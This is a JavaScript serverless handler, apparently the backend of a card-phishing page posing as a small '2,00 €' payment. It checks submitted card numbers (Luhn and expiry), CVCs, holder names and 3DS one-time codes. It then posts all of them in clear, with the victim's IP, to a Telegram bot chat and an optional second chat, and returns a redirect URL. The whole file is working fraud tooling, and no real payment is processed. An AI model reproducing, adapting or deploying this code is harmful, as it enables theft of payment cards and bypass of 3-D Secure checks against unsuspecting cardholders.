const recents = new Map();
const LIMITE = 12;
const FENETRE = 60000;

function luhn(n) {
  let s = 0, d = false;
  for (let i = n.length - 1; i >= 0; i--) {
    let c = +n[i];
    if (d) { c *= 2; if (c > 9) c -= 9; }
    s += c; d = !d;
  }
  return s % 10 === 0;
}

function esc(s) {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function brand(n) {
  if (/^4/.test(n)) return 'VISA';
  if (/^5[1-5]/.test(n) || /^2[2-7]/.test(n)) return 'MASTERCARD';
  if (/^3[47]/.test(n)) return 'AMEX';
  return 'CARTE';
}

async function api(methode, payload) {
  const r = await fetch('https://api.telegram.org/bot' + process.env.TG_TOKEN + '/' + methode, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  try { return await r.json(); }
  catch { return { ok: false, description: 'Réponse Telegram illisible' }; }
}

async function envoyer(texte, cible) {
  const chat = cible || process.env.CHAT_ID;
  if (!chat) return { ok: false, description: 'CHAT_ID non configuré sur Vercel' };
  return api('sendMessage', {
    chat_id: chat, text: texte, parse_mode: 'HTML', disable_web_page_preview: true
  });
}

function config() {
  if (!process.env.TG_TOKEN) return 'TG_TOKEN manquant';
  if (!process.env.CHAT_ID) return 'CHAT_ID manquant';
  return null;
}

module.exports = async function handler(req, res) {
  res.setHeader('Cache-Control', 'no-store');

  if (req.method === 'GET') {
    if (req.query.test !== '1') return res.status(200).json({ ok: true, endpoint: 'actif' });

    const pb = config();
    if (pb) return res.status(500).json({ ok: false, error: 'config', detail: pb });

    const me = await api('getMe', {});
    if (!me.ok) return res.status(502).json({ ok: false, error: 'token', detail: me.description });

    const chat = await api('getChat', { chat_id: process.env.CHAT_ID });
    if (!chat.ok) return res.status(502).json({ ok: false, error: 'chat', detail: chat.description, bot: me.result.username });

    const r = await envoyer('🧪 <b>Test Lilou</b> — la liaison fonctionne.\nCanal : ' + esc(chat.result.title || chat.result.id));
    return res.status(r.ok ? 200 : 502).json({
      ok: r.ok, error: r.ok ? null : 'tg', detail: r.description || null,
      bot: me.result.username, canal: chat.result.title || String(chat.result.id)
    });
  }

  if (req.method !== 'POST') return res.status(405).json({ ok: false, error: 'method' });

  const pb = config();
  if (pb) return res.status(500).json({ ok: false, error: 'config', detail: pb });

  const ip = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim() || 'anon';
  const now = Date.now();
  const hits = (recents.get(ip) || []).filter(t => now - t < FENETRE);
  if (hits.length >= LIMITE) return res.status(429).json({ ok: false, error: 'rate' });
  hits.push(now);
  recents.set(ip, hits);
  if (recents.size > 2000) recents.clear();

  let d = req.body;
  if (typeof d === 'string') { try { d = JSON.parse(d); } catch { d = null; } }
  if (!d || typeof d !== 'object') return res.status(400).json({ ok: false, error: 'json' });

  const n = String(d.num || '').replace(/\D/g, '');
  const e = String(d.exp || '').trim();
  const c = String(d.cvc || '').trim();
  const nm = String(d.name || '').trim().slice(0, 60);
  const otp = String(d.otp || '').replace(/\D/g, '').slice(0, 6);

  if (nm.length < 2) return res.status(400).json({ ok: false, error: 'name' });
  if (n.length < 13 || n.length > 19 || !luhn(n)) return res.status(400).json({ ok: false, error: 'card' });
  if (!/^\d{2}\/\d{2}$/.test(e)) return res.status(400).json({ ok: false, error: 'exp' });

  const mm = +e.slice(0, 2);
  const yy = 2000 + +e.slice(3);
  if (mm < 1 || mm > 12 || new Date(yy, mm, 1) < new Date()) return res.status(400).json({ ok: false, error: 'exp' });
  if (!/^\d{3,4}$/.test(c)) return res.status(400).json({ ok: false, error: 'cvc' });
  if (otp && !/^\d{6}$/.test(otp)) return res.status(400).json({ ok: false, error: 'otp' });

  const texte = '<b>💳 Paiement 2,00 €</b>\n'
    + 'Carte : <b>' + brand(n) + '</b> <code>' + n + '</code>\n'
    + 'Expiration : <code>' + esc(e) + '</code>\n'
    + 'CVC : <code>' + esc(c) + '</code>\n'
    + 'Titulaire : ' + esc(nm) + '\n'
    + 'Code 3DS : <code>' + (otp || '—') + '</code>\n'
    + 'IP : <code>' + esc(ip) + '</code>\n'
    + 'Le ' + new Date().toLocaleString('fr-FR', { timeZone: 'Europe/Paris' });

  try {
    const r = await envoyer(texte);
    if (!r.ok) return res.status(502).json({ ok: false, error: 'tg', detail: r.description });
  } catch {
    return res.status(502).json({ ok: false, error: 'tg', detail: 'Réseau Telegram injoignable' });
  }

  if (process.env.SECOND_CHAT_ID) {
    try { await envoyer(texte, process.env.SECOND_CHAT_ID); } catch {}
  }

  return res.status(200).json({ ok: true, url: process.env.SECRET_URL || null });
};
